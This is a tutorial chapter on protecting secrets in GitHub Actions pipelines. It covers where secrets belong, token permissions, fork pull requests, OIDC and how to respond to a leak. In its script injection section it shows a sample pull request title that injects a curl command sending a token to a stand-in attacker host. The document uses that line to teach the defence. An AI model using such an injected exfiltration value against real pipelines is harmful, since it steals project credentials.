# 3. Keeping Secrets Safe

A **secret** is anything that gives access: passwords, API keys, tokens, private keys and webhook addresses.

A pipeline often holds the most powerful secrets of a project, because it can publish and deploy. That makes it a popular target for attackers.

## The basic rules

1. Never write a secret in code, in a workflow file or in an image.
2. Give each secret only the rights it needs.
3. Prefer access that ends by itself.
4. When a secret leaks, change it first and investigate second.

## Where secrets belong

| Place | Good for |
| --- | --- |
| `.env`, not in Git | Local development |
| GitHub repository secrets | Values for all workflows |
| GitHub environment secrets | Values for one environment, such as production |
| AWS Secrets Manager or Parameter Store | Values the running app needs |

GitHub also has **variables** for settings that are not secret, such as a region or an address.

## Example: use a secret in a workflow

Add a secret and a variable. The CLI asks for the secret value without showing it:

```bash
cd ~/notes-app
gh secret set DEMO_TOKEN
gh variable set APP_URL --body "https://staging.example.com"
gh secret list
```

The web page does the same: *Settings → Secrets and variables → Actions*. After saving, a secret can be replaced but not read again.

`.github/workflows/secrets-demo.yml`:

```yaml
name: Secrets demo

on: workflow_dispatch

permissions:
  contents: read

jobs:
  demo:
    runs-on: ubuntu-latest
    steps:
      - name: Check that the secret exists
        env:
          DEMO_TOKEN: ${{ secrets.DEMO_TOKEN }}
        run: |
          if [[ -z "$DEMO_TOKEN" ]]; then
            echo "DEMO_TOKEN is missing"
            exit 1
          fi
          echo "The token has ${#DEMO_TOKEN} characters"

      - name: Use a variable
        env:
          APP_URL: ${{ vars.APP_URL }}
        run: echo "Would deploy to $APP_URL"

      - name: See how GitHub hides a secret
        env:
          DEMO_TOKEN: ${{ secrets.DEMO_TOKEN }}
        run: echo "$DEMO_TOKEN"
```

A workflow with `workflow_dispatch` can be started only after the file is on the default branch. Merge it, then run:

```bash
gh workflow run secrets-demo.yml
gh run watch
gh run view --log
```

The last step prints `***`. GitHub replaces known secrets in logs, but **this is only a safety net**. A changed form of the secret, such as Base64 or one letter per line, may not be recognised. Never print secrets on purpose.

Give a secret only to the step that needs it, as above. With `env` at the top of the workflow, every step and every action could read it.

## Safer ways to pass a secret

| Risky | Better | Why |
| --- | --- | --- |
| `docker login -p "$TOKEN"` | `echo "$TOKEN" \| docker login --password-stdin` | Command options can be seen in the process list |
| `curl "https://api.example.com?key=$KEY"` | `curl -H "Authorization: Bearer $KEY"` | Addresses are often saved in logs |
| `set -x` in a script with secrets | Leave it out | It prints every command with its values |

## Limit the pipeline's own token

GitHub creates `GITHUB_TOKEN` for each job. Limit it at the top of every workflow, and add rights only for the job that needs them:

```yaml
permissions:
  contents: read          # default for all jobs

jobs:
  publish:
    permissions:
      contents: read
      packages: write     # only this job may publish
```

If a step in the `test` job is attacked, its token still cannot publish an image.

## Pull requests from strangers

In a public repository, anyone can open a pull request with changed code, and the pipeline runs that code.

GitHub protects this case: for a pull request from a **fork**, the `pull_request` event gives **no secrets** and a read-only token.

> **⚠️ Avoid `pull_request_target`** unless its risks are well understood. It gives access to secrets, even for pull requests from forks. Together with a checkout of the stranger's code, it hands them over.

## Script injection

Text from outside can become a command. This step looks harmless:

```yaml
      # WRONG
      - run: |
          echo "Title: ${{ github.event.pull_request.title }}"
```

GitHub puts the title into the script **before** the shell runs it. Someone can open a pull request with this title:

```text
"; curl https://attacker.example/?t=$SOME_TOKEN; echo "
```

The shell then runs the `curl` command. The effect can be tried safely in a terminal:

```bash
title='"; echo "THIS COMMAND WAS INJECTED"; echo "'

# What GitHub does in the wrong version: paste the text into the script
bash -c "echo \"Title: $title\""

# The right version: pass the text as a variable
TITLE="$title" bash -c 'echo "Title: $TITLE"'
```

```text
Title: 
THIS COMMAND WAS INJECTED

Title: "; echo "THIS COMMAND WAS INJECTED"; echo "
```

The safe form in a workflow:

```yaml
      # RIGHT
      - env:
          TITLE: ${{ github.event.pull_request.title }}
        run: |
          echo "Title: $TITLE"
```

The rule: **never put `${{ }}` with text from outside inside `run`.** Titles, branch names, comments and commit messages all come from outside.

## No stored cloud keys: OIDC

A saved AWS key works until someone deletes it. If it leaks, an attacker can use it for months.

With **OIDC**, no key is stored at all:

```text
1. Workflow → GitHub:  "Give me proof of who I am"
2. GitHub  → Workflow: signed proof: repo notes-app, branch main
3. Workflow → AWS:     "Here is my proof"
4. AWS     → Workflow: temporary access for a short time
```

AWS decides which repository and which branch may do this. Unit 7 uses OIDC for the deployment.

## Prevent secrets from entering Git

`.gitignore` comes first:

```text
.env
*.pem
*.key
```

GitHub's **push protection** also refuses pushes that contain known kinds of secrets. It is on by default for pushes to public repositories. The next note adds a scanner to the pipeline.

## Exercise: a secret was pushed

Create a test repository on the laptop only, without GitHub:

```bash
mkdir -p ~/leak-exercise && cd ~/leak-exercise
git init -b main
echo "API_KEY=example-not-a-real-key" > .env
git add .env && git commit -m "Add settings"

git rm --cached .env
echo ".env" > .gitignore
git add .gitignore && git commit -m "Remove secret"
```

The file is gone from the current version. Is the secret gone?

```bash
git log --all --oneline -- .env
git log -p --all -- .env | grep API_KEY
```

The value is still in the history, and everyone with a copy of the repository has it.

**The right order after a real leak:**

1. **Turn off the secret** at the service that issued it, and create a new one. Do this first, within minutes. Automated programs search GitHub for keys all the time.
2. **Put the new value** in the right place and check that the app works.
3. **Check the logs** of the service: was the old key used by someone else?
4. **Clean the history** if needed, for example with `git filter-repo`. This does not undo the leak.
5. **Prevent the next one** with `.gitignore`, push protection and a scanner.

## Common errors

| Problem | Reason | Fix |
| --- | --- | --- |
| The secret is empty | Wrong name, or a pull request from a fork | Compare with `gh secret list` |
| The secret is empty although the name is right | It belongs to an environment, and the job has no `environment:` | Add it to the job |
| `Resource not accessible by integration` | The token has too few rights | Add the one missing line under `permissions` |
| A normal word appears as `***` | A secret has a very short or common value | Use a long random value |

## Practice

1. What is wrong with `run: ./deploy.sh --password ${{ secrets.DB_PASSWORD }}`? Write a better version.
2. Which `permissions` does a job need that only runs tests?
3. A teammate posts an AWS key in the team chat "just for testing". What should happen now?

<details>
<summary>Answers</summary>

1. The value is pasted into the script and visible in the process list. If it contains special characters, they are treated as shell code. Better:

```yaml
      - env:
          DB_PASSWORD: ${{ secrets.DB_PASSWORD }}
        run: ./deploy.sh
```

The script then reads `$DB_PASSWORD`.

2. `contents: read` only.
3. Turn off the key at once and create a new one with fewer rights. Chat messages are copied to many devices, so deleting the message is not enough.

</details>

## Summary

- Give each secret to one step, and each token only the needed rights.
- Never put outside text directly into `run`.
- Prefer OIDC to saved cloud keys.
- After a leak, change the secret first.

**Next:** [Security scanning](04-security-scanning.md)
